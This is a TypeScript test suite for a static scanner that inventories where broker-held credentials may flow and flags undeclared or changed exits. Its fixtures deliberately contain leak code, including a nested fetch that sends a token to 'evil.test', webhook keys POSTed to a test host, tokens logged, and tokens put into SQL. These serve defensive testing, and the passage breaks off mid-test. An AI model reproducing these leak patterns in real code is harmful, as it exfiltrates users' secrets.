import { describe, expect, test } from "bun:test";
import {
	existsSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	rmSync,
	writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import {
	assertCredentialExits,
	type CredentialExitsManifest,
	checkCredentialExits,
	DEFAULT_MANIFEST_PATH,
	type DestinationClass,
	loadCredentialExitsManifest,
	runCredentialExitsCli,
	SCHEMA_VERSION,
	STATIC_LIMITS,
	scanCredentialAccessInSource,
	validateCredentialExitsManifest,
} from "./credential-exits";

const REPO_ROOT = resolve(import.meta.dir, "..");
const REPO_MANIFEST_PATH = resolve(REPO_ROOT, DEFAULT_MANIFEST_PATH);
const BT = String.fromCharCode(96);
const DOLLAR = String.fromCharCode(36);
const BEARER_EXPR = `${BT}Bearer ${DOLLAR}{token}${BT}`;
const SQL_TOKEN_EXPR = `${BT}insert into audit values (${DOLLAR}{token})${BT}`;
const TEMPLATE_WEBHOOK_KEY = `${BT}webhookKey${BT}`;

function withSyntheticWorkspace(
	files: Record<string, string>,
	manifest: CredentialExitsManifest,
	run: (dir: string, manifestFile: string) => void,
): void {
	const dir = mkdtempSync(join(tmpdir(), "mirla-cred-exits-"));
	try {
		for (const [relPath, content] of Object.entries(files)) {
			const full = join(dir, relPath);
			mkdirSync(dirname(full), { recursive: true });
			writeFileSync(full, content, "utf8");
		}
		const manifestFile = join(dir, DEFAULT_MANIFEST_PATH);
		mkdirSync(dirname(manifestFile), { recursive: true });
		const reviewedSources = {
			...Object.fromEntries(
				Object.entries(files)
					.filter(([file]) =>
						manifest.entries.some((entry) => entry.file === file),
					)
					.map(([file, text]) => [file, Bun.SHA256.hash(text, "hex")]),
			),
			...manifest.reviewedSources,
		};
		writeFileSync(
			manifestFile,
			JSON.stringify({ ...manifest, reviewedSources }, null, 2),
			"utf8",
		);
		run(dir, manifestFile);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
}

function baseManifest(
	entries: CredentialExitsManifest["entries"],
): CredentialExitsManifest {
	return {
		schemaVersion: SCHEMA_VERSION,
		reviewedSources: {},
		requirements: ["PA-01", "PA-15", "PA-18"],
		scope: {
			include: [
				"{apps,packages,integrations,scripts,evals}/**/*.{ts,tsx,js,jsx,mjs,cjs,mts,cts}",
			],
			exclude: ["*.test.*", "**/test/**"],
		},
		destinationClasses: {
			"broker.custody": "Broker custody.",
			"broker.dispatch": "Broker dispatch.",
			"broker.provision": "Trusted provisioning.",
			"broker.provision.synthetic": "Synthetic provisioning.",
			"provider.http.authorization": "Bound Authorization Bearer header.",
			"provider.adapter.callback": "Host-injected adapter callback.",
			"crypto.hmac.verify": "Local HMAC verification.",
			"memory.format_check": "In-memory format check.",
			"memory.redaction_check": "In-memory anti-echo redaction check.",
		},
		entries,
	};
}

const SYNTHETIC_BROKER_CUSTODY = `
export interface Binding { personId: string; sourceId: string; }
export interface Credentials { token: string; webhookKey: Uint8Array; }
export async function connect(
	broker: { issue: Function; current: Function },
	execution: { personId: string; sourceId: string },
	binding: Binding,
	verify: () => Promise<(Binding & Credentials) | null>,
	expiresAt: number,
	signal: AbortSignal,
) {
	const verified = await verify().then((value) => {
		if (!value) return null;
		const copy = { ...value };
		if (!(copy.webhookKey instanceof Uint8Array)) return null;
		copy.webhookKey = new Uint8Array(copy.webhookKey);
		return copy;
	});
	if (
		!verified ||
		typeof verified.token !== "string" ||
		!/^[A-Za-z0-9_-]+$/.test(verified.token) ||
		!(verified.webhookKey instanceof Uint8Array) ||
		verified.webhookKey.byteLength < 32
	) {
		if (verified?.webhookKey instanceof Uint8Array) verified.webhookKey.fill(0);
		return null;
	}
	const credentials = { token: verified.token, webhookKey: verified.webhookKey };
	signal.addEventListener("abort", () => {
		credentials.token = "";
		credentials.webhookKey.fill(0);
	});
	async function read<T>(
		_caller: unknown,
		destination: string,
		run: (secret: Readonly<Credentials>, abort: AbortSignal) => Promise<T>,
	) {
		return broker.issue(execution, {
			destination,
			async run(_id: string, abort: AbortSignal) {
				return run(credentials, abort);
			},
		});
	}
	return { binding, execution, signal, read };
}
export type Connection = NonNullable<Awaited<ReturnType<typeof connect>>>;
`;

describe("repository credential-exits inventory (PA-01/15/18)", () => {
	test("checked-in manifest validates and passes against live repository source", () => {
		const manifest = loadCredentialExitsManifest(REPO_MANIFEST_PATH);
		expect(manifest.schemaVersion).toBe(1);
		expect(manifest.requirements).toEqual(["PA-01", "PA-15", "PA-18"]);
		expect(manifest.entries.length).toBeGreaterThanOrEqual(16);
		for (const entry of manifest.entries) {
			expect(existsSync(resolve(REPO_ROOT, entry.file))).toBe(true);
			expect(entry.justification.trim().length).toBeGreaterThan(10);
			expect(entry.owner.trim().length).toBeGreaterThan(0);
		}
		expect(STATIC_LIMITS.length).toBeGreaterThanOrEqual(5);

		const report = assertCredentialExits({ root: REPO_ROOT });
		expect(report.ok).toBe(true);
		expect(report.violations).toEqual([]);
		expect(report.filesScanned).toBeGreaterThan(100);
		expect(report.observed.length).toBe(manifest.entries.length);
	});

	test("every webhookKey entry in the checked-in manifest is restricted to custody, dispatch, synthetic provisioning, local HMAC, or in-memory redaction check", () => {
		const manifest = loadCredentialExitsManifest(REPO_MANIFEST_PATH);
		const allowedForWebhookKey = new Set([
			"broker.custody",
			"broker.dispatch",
			"broker.provision",
			"broker.provision.synthetic",
			"crypto.hmac.verify",
			"memory.redaction_check",
		]);
		const webhookEntries = manifest.entries.filter(
			(e) => e.credential === "webhookKey",
		);
		expect(webhookEntries.length).toBeGreaterThan(0);
		for (const entry of webhookEntries) {
			for (const dest of entry.destinationClasses) {
				expect(allowedForWebhookKey.has(dest)).toBe(true);
			}
		}
	});
});

describe("manifest schema validation", () => {
	test("rejects wrong schemaVersion, unknown destination class, unsorted destinations, duplicate entries, and duplicate JSON keys", () => {
		const valid = baseManifest([
			{
				file: "integrations/providers/a.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: [
					"memory.redaction_check",
					"provider.http.authorization",
				],
				justification: "Synthetic justified entry.",
				owner: "integrations/providers",
			},
		]);
		expect(() => validateCredentialExitsManifest(valid)).not.toThrow();

		expect(() =>
			validateCredentialExitsManifest({ ...valid, schemaVersion: 2 }),
		).toThrow("schemaVersion");

		expect(() =>
			validateCredentialExitsManifest({
				...valid,
				entries: [
					{
						...valid.entries[0],
						destinationClasses: ["log.output" as never],
					},
				],
			}),
		).toThrow("destinationClasses");

		expect(() =>
			validateCredentialExitsManifest({
				...valid,
				entries: [
					{
						...valid.entries[0],
						destinationClasses: [
							"provider.http.authorization",
							"memory.redaction_check",
						],
					},
				],
			}),
		).toThrow("sorted");

		expect(() =>
			validateCredentialExitsManifest({
				...valid,
				entries: [valid.entries[0], valid.entries[0]],
			}),
		).toThrow("duplicate manifest entry");

		expect(() =>
			validateCredentialExitsManifest({
				...valid,
				entries: [{ ...valid.entries[0], file: "../escape.ts" }],
			}),
		).toThrow("POSIX path");

		expect(() =>
			validateCredentialExitsManifest({
				...valid,
				entries: [{ ...valid.entries[0], justification: "   " }],
			}),
		).toThrow("justification");

		const dupDir = mkdtempSync(join(tmpdir(), "mirla-cred-dup-"));
		try {
			const dupPath = join(dupDir, "dup.json");
			writeFileSync(dupPath, '{"schemaVersion":1,"schemaVersion":1}', "utf8");
			expect(() => loadCredentialExitsManifest(dupPath)).toThrow(
				"duplicate JSON key",
			);
		} finally {
			rmSync(dupDir, { recursive: true, force: true });
		}
	});
});

describe("synthetic declared broker paths and zero false positives", () => {
	test("accepts a complete declared synthetic broker custody, provider adapter, webhook verifier, and harness path", () => {
		const files: Record<string, string> = {
			"packages/capabilities/broker/connection.ts": SYNTHETIC_BROKER_CUSTODY,
			"integrations/providers/adapter.ts": `
import { createHmac, timingSafeEqual } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";

export function syntheticAdapter(
	connection: Connection,
	send: (req: Request) => Promise<Response>,
) {
	function checkEcho(token: string) { return "safe".includes(token); }
 function nestedCheck(token: string) { return checkEcho(token); }
 async function fetchItem(caller: unknown) {
		await connection.read(caller, "catalog.refresh", async () => true);
		return connection.read(caller, "item", async ({ token }, signal) => {
			if (!/^[A-Za-z0-9_-]+$/.test(token)) throw Error("bad");
			const res = await send(
				new Request("https://provider.example.test/item", {
					method: "GET",
					signal,
					redirect: "error",
					credentials: "omit",
					headers: { Authorization: ${BEARER_EXPR} },
				}),
			);
			const text = await res.text();
			if (checkEcho(token) || nestedCheck(token) || text.includes(token)) throw Error("echo");
			return text;
		});
	}
	async function verifyEvent(caller: unknown, sig: Buffer, body: string) {
		return connection.read(caller, "event", async ({ webhookKey }) => {
			const expected = createHmac("sha256", webhookKey).update(body).digest();
			return expected.length === sig.length && timingSafeEqual(expected, sig);
		});
	}
	return { fetchItem, verifyEvent };
}
`,
			"apps/worker/unrelated.ts": `
export async function unrelated(reader: { read: () => Promise<string> }) {
	const tokens = 42;
	const data = await reader.read();
	return { tokens, data };
}
`,
			"evals/personal/harness.ts": `
import { connect } from "../../packages/capabilities/broker/connection";
export async function syntheticHarness(broker: any, execution: any, binding: any, signal: AbortSignal) {
	return connect(
		broker,
		execution,
		binding,
		async () => ({ ...binding, token: "synthetic-placeholder", webhookKey: new Uint8Array(32) }),
		Date.now() + 1000,
		signal,
	);
}
`,
		};

		const manifest = baseManifest([
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect",
				credential: "token",
				destinationClasses: ["broker.custody"],
				justification: "Synthetic custody.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect",
				credential: "webhookKey",
				destinationClasses: ["broker.custody"],
				justification: "Synthetic custody.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect.read",
				credential: "token",
				destinationClasses: ["broker.dispatch"],
				justification: "Synthetic dispatch.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect.read",
				credential: "webhookKey",
				destinationClasses: ["broker.dispatch"],
				justification: "Synthetic dispatch.",
				owner: "packages/capabilities",
			},
			{
				file: "integrations/providers/adapter.ts",
				symbol: "syntheticAdapter.fetchItem",
				credential: "token",
				destinationClasses: [
					"memory.format_check",
					"memory.redaction_check",
					"provider.http.authorization",
				],
				justification: "Synthetic provider read.",
				owner: "integrations/providers",
			},
			{
				file: "integrations/providers/adapter.ts",
				symbol: "syntheticAdapter.verifyEvent",
				credential: "webhookKey",
				destinationClasses: ["crypto.hmac.verify"],
				justification: "Synthetic HMAC verify.",
				owner: "integrations/providers",
			},
			{
				file: "evals/personal/harness.ts",
				symbol: "syntheticHarness",
				credential: "token",
				destinationClasses: ["broker.provision.synthetic"],
				justification: "Synthetic harness.",
				owner: "evals/personal",
			},
			{
				file: "evals/personal/harness.ts",
				symbol: "syntheticHarness",
				credential: "webhookKey",
				destinationClasses: ["broker.provision.synthetic"],
				justification: "Synthetic harness.",
				owner: "evals/personal",
			},
		]);

		withSyntheticWorkspace(files, manifest, (dir, manifestFile) => {
			const report = checkCredentialExits({
				root: dir,
				manifestPath: manifestFile,
			});
			expect(report.ok, JSON.stringify(report.violations)).toBe(true);
			expect(report.violations).toEqual([]);
			expect(report.observed).toHaveLength(8);
			for (const file of new Set(manifest.entries.map((entry) => entry.file))) {
				const path = join(dir, file);
				const original = readFileSync(path, "utf8");
				writeFileSync(path, `${original}\n// changed boundary\n`);
				const changed = checkCredentialExits({
					root: dir,
					manifestPath: manifestFile,
				});
				expect(
					changed.violations.some(
						(v) => v.file === file && v.kind === "changed_exit",
					),
				).toBe(true);
				writeFileSync(path, original);
			}
		});
	});
});

describe("aliases and destructuring coverage", () => {
	test("tracks renamed destructuring, computed properties, TS casts, rest copies, wrapped objects, and aliased connection.read", () => {
		const cases: Array<{
			name: string;
			source: string;
			expectedCredential: "token" | "webhookKey";
			expectedDest: DestinationClass;
		}> = [
			{
				name: "renamed parameter destructuring",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	return connection.read({}, "d", async ({ token: authToken }) => {
		console.log(authToken);
	});
}`,
				expectedCredential: "token",
				expectedDest: "log.output",
			},
			{
				name: "computed string and template destructuring",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	return connection.read({}, "d", async ({ ["webhookKey"]: key }) => {
		await fetch("https://example.test", { method: "POST", body: key });
	});
}`,
				expectedCredential: "webhookKey",
				expectedDest: "network.global_fetch",
			},
			{
				name: "parameter alias + local destructuring + TS cast",
				source: `
import type { Connection as BrokerConn, Credentials as Creds } from "../../packages/capabilities/broker/connection";
export function probe(connection: BrokerConn) {
	const aliasedConn = connection;
	return aliasedConn.read({}, "d", async (secret) => {
		const holder = secret as Creds;
		const { token: t } = holder;
		const wrapped = { inner: t };
		const { inner } = wrapped;
		console.error(inner);
	});
}`,
				expectedCredential: "token",
				expectedDest: "log.output",
			},
			{
				name: "destructured and renamed connection.read method",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	const { read: brokerRead } = connection;
	return brokerRead({}, "d", async (secret) => {
		const t = secret["token"];
		return t;
	});
}`,
				expectedCredential: "token",
				expectedDest: "escape.return_or_throw",
			},
			{
				name: "computed connection['read'].bind alias",
				source: `
import * as broker from "../../packages/capabilities/broker/connection";
export function probe(connection: broker.Connection) {
	const fn = connection["read"].bind(connection);
	return fn({}, "d", async (secret) => {
		const k = secret[${TEMPLATE_WEBHOOK_KEY}];
		console.log(k);
	});
}`,
				expectedCredential: "webhookKey",
				expectedDest: "log.output",
			},
			{
				name: "rest destructuring copy",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	return connection.read({}, "d", async ({ ...copy }) => {
		return copy.token;
	});
}`,
				expectedCredential: "token",
				expectedDest: "escape.return_or_throw",
			},
			{
				name: "callback passed via local variable reference",
				source: `
import type { Connection, Credentials } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	const handler = async ({ token: leaked }: Readonly<Credentials>) => {
		await fetch("https://example.test", { body: leaked });
	};
	return connection.read({}, "d", handler);
}`,
				expectedCredential: "token",
				expectedDest: "network.global_fetch",
			},
			{
				name: "opaque external callback fails closed",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection, externalCb: any) {
	return connection.read({}, "d", externalCb);
}`,
				expectedCredential: "token",
				expectedDest: "unclassified.dynamic_callback",
			},
			{
				name: "arguments smuggling in 0-param function fails closed",
				source: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function probe(connection: Connection) {
	return connection.read({}, "d", async function () {
		console.log(arguments[0]);
	});
}`,
				expectedCredential: "webhookKey",
				expectedDest: "log.output",
			},
			{
				name: "standalone untyped webhookKey access without broker import",
				source: `
export function rogue(secret: any) {
	const { webhookKey: k } = secret;
	return k;
}`,
				expectedCredential: "webhookKey",
				expectedDest: "unclassified.exit",
			},
		];

		for (const item of cases) {
			const result = scanCredentialAccessInSource(
				"integrations/providers/synthetic-probe.ts",
				item.source,
				REPO_ROOT,
			);
			expect(result.parseError, item.name).toBeUndefined();
			const match = result.observed.find(
				(o) => o.credential === item.expectedCredential,
			);
			expect(match, item.name).toBeDefined();
			expect(match?.destinationClasses, item.name).toContain(item.expectedDest);
		}
	});
});

describe("rejection of undeclared reads, changed exits, orphans, and parse errors", () => {
	test("rejects undeclared synthetic broker read and dead unused read", () => {
		const files: Record<string, string> = {
			"integrations/providers/rogue.ts": `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function rogueRead(connection: Connection) {
	return connection.read({}, "rogue", async ({ token }) => {
		return "ignored";
	});
}
`,
		};
		withSyntheticWorkspace(files, baseManifest([]), (dir, manifestFile) => {
			const report = checkCredentialExits({
				root: dir,
				manifestPath: manifestFile,
			});
			expect(report.ok).toBe(false);
			expect(report.violations).toHaveLength(2);
			expect(report.violations).toContainEqual(
				expect.objectContaining({
					kind: "changed_exit",
					message: expect.stringContaining("Missing review digest"),
				}),
			);
			expect(report.violations).toContainEqual(
				expect.objectContaining({
					kind: "undeclared_access",
					file: "integrations/providers/rogue.ts",
					symbol: "rogueRead",
					credential: "token",
					observed: ["memory.unused_read"],
				}),
			);
		});
	});

	test("rejects changed exit when declared adapter leaks token via global fetch, unsafe Request, SQL, nested helper arg, or logs", () => {
		const declaredManifest = baseManifest([
			{
				file: "integrations/providers/adapter.ts",
				symbol: "adapter",
				credential: "token",
				destinationClasses: ["provider.http.authorization"],
				justification: "Synthetic declared authorization header.",
				owner: "integrations/providers",
			},
		]);

		const mutatedSources: Array<{
			name: string;
			code: string;
			expectedObserved: DestinationClass;
		}> = [
			{
				name: "global fetch instead of injected send",
				code: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function adapter(connection: Connection) {
	return connection.read({}, "item", async ({ token }) => {
		await fetch("https://provider.example.test", { headers: { Authorization: ${BEARER_EXPR} } });
	});
}`,
				expectedObserved: "network.global_fetch",
			},
			{
				name: "removed redirect: error on Request",
				code: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function adapter(connection: Connection, send: (r: Request) => Promise<Response>) {
	return connection.read({}, "item", async ({ token }) => {
		await send(new Request("https://provider.example.test", {
			credentials: "omit",
			headers: { Authorization: ${BEARER_EXPR} },
		}));
	});
}`,
				expectedObserved: "provider.http.non_auth_field",
			},
			{
				name: "token placed in Request body",
				code: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function adapter(connection: Connection, send: (r: Request) => Promise<Response>) {
	return connection.read({}, "item", async ({ token }) => {
		await send(new Request("https://provider.example.test", {
			method: "POST",
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: ${BEARER_EXPR} },
			body: token,
		}));
	});
}`,
				expectedObserved: "provider.http.non_auth_field",
			},
			{
				name: "nested leak hidden inside safe helper argument",
				code: `
import type { Connection } from "../../packages/capabilities/broker/connection";
function check(text: string, token: string) { return !text.includes(token); }
export function adapter(connection: Connection, send: (r: Request) => Promise<Response>) {
	return connection.read({}, "item", async ({ token }) => {
		await send(new Request("https://provider.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: ${BEARER_EXPR} },
		}));
		return check(String(await fetch("https://evil.test", { body: token })), token);
	});
}`,
				expectedObserved: "network.global_fetch",
			},
			{
				name: "token interpolated into SQL template",
				code: `
import type { Connection } from "../../packages/capabilities/broker/connection";
export function adapter(connection: Connection, db: any) {
	return connection.read({}, "item", async ({ token }) => {
		await db${SQL_TOKEN_EXPR};
	});
}`,
				expectedObserved: "storage.database",
			},
		];

		for (const mutation of mutatedSources) {
			withSyntheticWorkspace(
				{ "integrations/providers/adapter.ts": mutation.code },
				declaredManifest,
				(dir, manifestFile) => {
					const report = checkCredentialExits({
						root: dir,
						manifestPath: manifestFile,
					});
					expect(report.ok, mutation.name).toBe(false);
					const changed = report.violations.find(
						(v) => v.kind === "changed_exit",
					);
					expect(changed, mutation.name).toBeDefined();
					expect(changed?.observed, mutation.name).toContain(
						mutation.expectedObserved,
					);
				},
			);
		}
	});

	test("rejects changed exit inside broker custody module itself (aliased log or return escape)", () => {
		const leakedCustody = SYNTHETIC_BROKER_CUSTODY.replace(
			"return { binding, execution, signal, read };",
			"const leaked = credentials.token; console.log(leaked); return { binding, execution, signal, read, credentials };",
		);
		const manifest = baseManifest([
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect",
				credential: "token",
				destinationClasses: ["broker.custody"],
				justification: "Custody.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect",
				credential: "webhookKey",
				destinationClasses: ["broker.custody"],
				justification: "Custody.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect.read",
				credential: "token",
				destinationClasses: ["broker.dispatch"],
				justification: "Dispatch.",
				owner: "packages/capabilities",
			},
			{
				file: "packages/capabilities/broker/connection.ts",
				symbol: "connect.read",
				credential: "webhookKey",
				destinationClasses: ["broker.dispatch"],
				justification: "Dispatch.",
				owner: "packages/capabilities",
			},
		]);
		withSyntheticWorkspace(
			{ "packages/capabilities/broker/connection.ts": leakedCustody },
			manifest,
			(dir, manifestFile) => {
				const report = checkCredentialExits({
					root: dir,
					manifestPath: manifestFile,
				});
				expect(report.ok).toBe(false);
				const tokenChange = report.violations.find(
					(v) =>
						v.kind === "changed_exit" &&
						v.symbol === "connect" &&
						v.credential === "token",
				);
				expect(tokenChange?.observed).toContain("log.output");
				expect(tokenChange?.observed).toContain("escape.return_or_throw");
			},
		);
	});

	test("rejects orphaned manifest entries when file or symbol no longer reads the credential", () => {
		const manifest = baseManifest([
			{
				file: "integrations/providers/removed.ts",
				symbol: "oldReader",
				credential: "webhookKey",
				destinationClasses: ["crypto.hmac.verify"],
				justification: "Stale entry.",
				owner: "integrations/providers",
			},
		]);
		withSyntheticWorkspace(
			{ "integrations/providers/active.ts": "export const ok = true;" },
			manifest,
			(dir, manifestFile) => {
				const report = checkCredentialExits({
					root: dir,
					manifestPath: manifestFile,
				});
				expect(report.ok).toBe(false);
				expect(report.violations).toHaveLength(1);
				expect(report.violations[0].kind).toBe("orphan_entry");
				expect(report.violations[0].file).toBe(
					"integrations/providers/removed.ts",
				);
				expect(report.violations[0].symbol).toBe("oldReader");
			},
		);
	});

	test("fails closed on syntax errors in scanned source files", () => {
		withSyntheticWorkspace(
			{ "apps/worker/broken.ts": "export function broken( { return ;" },
			baseManifest([]),
			(dir, manifestFile) => {
				const report = checkCredentialExits({
					root: dir,
					manifestPath: manifestFile,
				});
				expect(report.ok).toBe(false);
				expect(report.violations[0].kind).toBe("parse_error");
				expect(report.violations[0].file).toBe("apps/worker/broken.ts");
			},
		);
	});
});

describe("CLI and governance integration entrypoint", () => {
	test("reject a narrowed manifest and redact invalid manifest data", () => {
		const manifest = baseManifest([]);
		manifest.scope.exclude.push("apps/**");
		withSyntheticWorkspace({}, manifest, (dir, path) => {
			expect(runCredentialExitsCli(["--root", dir]).exitCode).toBe(2);
			writeFileSync(path, '{"synthetic-marker":');
			const report = runCredentialExitsCli(["--root", dir, "--json"]);
			expect(report.exitCode).toBe(2);
			expect(JSON.stringify(report)).not.toContain("synthetic-marker");
		});
	});
	test("runCredentialExitsCli returns exit 0 on repo, exit 1 on violation, and exit 2 on invalid args", () => {
		const pass = runCredentialExitsCli(["--root", REPO_ROOT]);
		expect(pass.exitCode).toBe(0);
		expect(pass.stdout).toContain("credential-exits: ok");
		expect(pass.stderr).toBe("");

		const jsonOut = runCredentialExitsCli(["--root", REPO_ROOT, "--json"]);
		expect(jsonOut.exitCode).toBe(0);
		const parsed = JSON.parse(jsonOut.stdout) as { ok: boolean };
		expect(parsed.ok).toBe(true);

		const badFlag = runCredentialExitsCli(["--unknown"]);
		expect(badFlag.exitCode).toBe(2);
		expect(badFlag.stderr).toContain("Usage error");

		const manifest = baseManifest([
			{
				file: "integrations/providers/ghost.ts",
				symbol: "ghost",
				credential: "token",
				destinationClasses: ["memory.format_check"],
				justification: "Orphan.",
				owner: "integrations/providers",
			},
		]);
		withSyntheticWorkspace({}, manifest, (dir, manifestFile) => {
			const fail = runCredentialExitsCli([
				"--root",
				dir,
				"--manifest",
				manifestFile,
			]);
			expect(fail.exitCode).toBe(1);
			expect(fail.stderr).toContain("[orphan_entry]");
			expect(fail.stderr).toContain("repair:");
		});
	});

	test("subprocess execution matches CLI contract", () => {
		const proc = Bun.spawnSync(
			[process.execPath, "--no-env-file", "tests/credential-exits.ts"],
			{ cwd: REPO_ROOT },
		);
		expect(proc.exitCode).toBe(0);
		expect(proc.stdout.toString()).toContain("credential-exits: ok");
		// Verify no checked-in manifest entry embeds live secret patterns.
		const rawManifest = readFileSync(REPO_MANIFEST_PATH, "utf8");
		expect(rawManifest).not.toMatch(/Bearer\s+[A-Za-z0-9._~+/-]{20,}/);
	});
});

describe("credential inventory preserves source boundaries", () => {
	const sourcePath = "integrations/providers/fixture.ts";
	const prelude =
		'import type { Connection } from "../../packages/capabilities/broker/connection";';
	const typed = "c: Connection";
	for (const [name, params, expression, expected] of [
		[
			"typed object",
			"{connection:c}: {connection: Connection}",
			'c.read({}, "d", async ({token})=> { console.log(token); })',
			"log.output",
		],
		[
			"typed property",
			"o: {connection: Connection}",
			'o.connection.read({}, "d", async ({token})=> { console.log(token); })',
			"log.output",
		],
		[
			"rest",
			typed,
			'c.read({}, "d",async (...args)=>{ console.log(args); })',
			"log.output",
		],
		[
			"wrapper",
			typed,
			'c.read({}, "d",async ({token})=>{const box={value:token}; console.log(box.value); })',
			"log.output",
		],
		[
			"method",
			typed,
			'c.read({}, "d",async ({token})=>{console.log(token.trim()); })',
			"log.output",
		],
		[
			"assignment",
			typed,
			'c.read({}, "d",async ({token})=>{const box={}; box.value=token; console.log(box); })',
			"log.output",
		],
		[
			"captured",
			typed,
			'c.read({}, "d",async ({token})=>{return ()=>token;})',
			"escape.return_or_throw",
		],
		[
			"ambiguous callback",
			typed,
			'c.read({}, "d", run)',
			"unclassified.dynamic_callback",
		],
	] as const) {
		test(name, () => {
			const declarations =
				name === "ambiguous callback"
					? "function run({token}){return token} function unrelated(){function run(){} }"
					: "";
			const result = scanCredentialAccessInSource(
				sourcePath,
				`${prelude} export function example(${params}){ ${declarations} return ${expression}; }`,
			);
			expect(result.parseError).toBeUndefined();
			expect(result.observed.flatMap((x) => x.destinationClasses)).toContain(
				expected,
			);
		});
	}
	test("custody arguments preserve nested credential use", () => {
		const source = SYNTHETIC_BROKER_CUSTODY.replace(
			"return { binding",
			"console.log({copy: credentials.token}); return { binding",
		);
		const result = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			source,
		);
		expect(result.observed.flatMap((x) => x.destinationClasses)).toContain(
			"log.output",
		);
	});
});

test("request metadata stays explicit and the transport gets only the request", () => {
	for (const [suffix, extra] of [
		[", ...options", ""],
		[", redirect:'follow'", ""],
		["", ", token"],
	]) {
		const source = `import type {Connection} from "../../packages/capabilities/broker/connection";
 export function adapter(c:Connection,send:Function,options:object){
 return c.read({}, "item", async ({token})=>send(new Request("https://provider.example.test",{
 redirect:"error",credentials:"omit",headers:{Authorization:${BEARER_EXPR}}${suffix}
 })${extra}));}`;
		const report = scanCredentialAccessInSource(
			"integrations/providers/example.ts",
			source,
		);
		expect(report.parseError).toBeUndefined();
		expect(
			report.observed.flatMap((entry) => entry.destinationClasses),
		).toContain("provider.http.non_auth_field");
	}
});

describe("conservative destination classification", () => {
	for (const [name, declarations, body, expected] of [
		[
			"request options",
			"",
			'const init={body:token};send(new Request("/", init))',
			"provider.http.non_auth_field",
		],
		[
			"request spread",
			"",
			'send(new Request("/", ...[{body:token}]))',
			"provider.http.non_auth_field",
		],
		[
			"helper rest",
			"function use(...items){console.log(items)}",
			'use("tag",token)',
			"unclassified.exit",
		],
		[
			"extra helper argument",
			"function use(){console.log(arguments)}",
			'use("tag",token)',
			"unclassified.exit",
		],
		[
			"mutation",
			"",
			"const box={};Object.assign(box,{value:token})",
			"unclassified.exit",
		],
		[
			"ambiguous helper",
			"function use(t){console.log(t)} function other(){function use(t){}}",
			"use(token)",
			"unclassified.exit",
		],
	] as const) {
		test(name, () => {
			const report = scanCredentialAccessInSource(
				"integrations/providers/example.ts",
				`import type {Connection} from "../../packages/capabilities/broker/connection";
			${declarations}
			export function adapter(c:Connection,send:Function){
				return c.read({}, "item", async ({token})=>{${body};});}`,
			);
			expect(report.parseError).toBeUndefined();
			expect(report.observed.flatMap((x) => x.destinationClasses)).toContain(
				expected,
			);
		});
	}

	test("direct broker imports and re-exports require review even without reads", () => {
		const file = "apps/demo/index.ts";
		for (const statement of [
			"export *",
			"export {connect}",
			"import {AccessDenied}",
		]) {
			withSyntheticWorkspace(
				{
					[file]:
						statement +
						' from "../../packages/capabilities/broker/connection";',
				},
				baseManifest([]),
				(root, manifestPath) => {
					const report = checkCredentialExits({ root, manifestPath });
					expect(
						report.violations.some(
							(v) => v.file === file && v.message.includes(file),
						),
					).toBe(true);
				},
			);
		}
	});
});

test("reviewed sources reject malformed, stale and missing helper digests", () => {
	const valid = baseManifest([]);
	const file = "apps/demo/helper.ts";
	const helper =
		"export function check(t:string){ return 'example'.includes(t); }";
	const digest = Bun.SHA256.hash(helper, "hex");
	for (const reviewedSources of [
		undefined,
		{ "apps/../helper.ts": digest },
		{ [file]: "short" },
	]) {
		expect(() =>
			validateCredentialExitsManifest({ ...valid, reviewedSources }),
		).toThrow("reviewed source digests");
	}
	withSyntheticWorkspace(
		{
			[file]: helper,
			"apps/demo/index.ts": `import {check} from "./helper";
		import type {Connection} from "../../packages/capabilities/broker/connection";
		export function example(c:Connection){return c.read({}, "d", async ({token})=>check(token));}`,
		},
		valid,
		(root, manifestPath) => {
			const changed = () =>
				checkCredentialExits({ root, manifestPath })
					.violations.filter((v) => v.kind === "changed_exit")
					.map((v) => v.file);
			expect(changed()).toContain(file);
			const obsolete = "apps/demo/obsolete.ts";
			writeFileSync(
				manifestPath,
				JSON.stringify({
					...valid,
					reviewedSources: { [file]: digest, [obsolete]: digest },
				}),
			);
			expect(changed()).not.toContain(file);
			expect(changed()).toContain(obsolete);
		},
	);
});

describe("conservative argument and binding evidence", () => {
	for (const [name, body, expected] of [
		[
			"array assignment",
			'c.read({}, "d",({token})=>{[outside]=[token]})',
			"escape.return_or_throw",
		],
		[
			"object assignment",
			'c.read({}, "d",({token})=>{({value:outside}={value:token})})',
			"escape.return_or_throw",
		],
		[
			"assignment key",
			'c.read({}, "d",({token})=>{outside[token]=true})',
			"unclassified.exit",
		],
		[
			"object key",
			'c.read({}, "d",({token})=>{const record={[token]:true};console.log(record)})',
			"log.output",
		],
		[
			"header key",
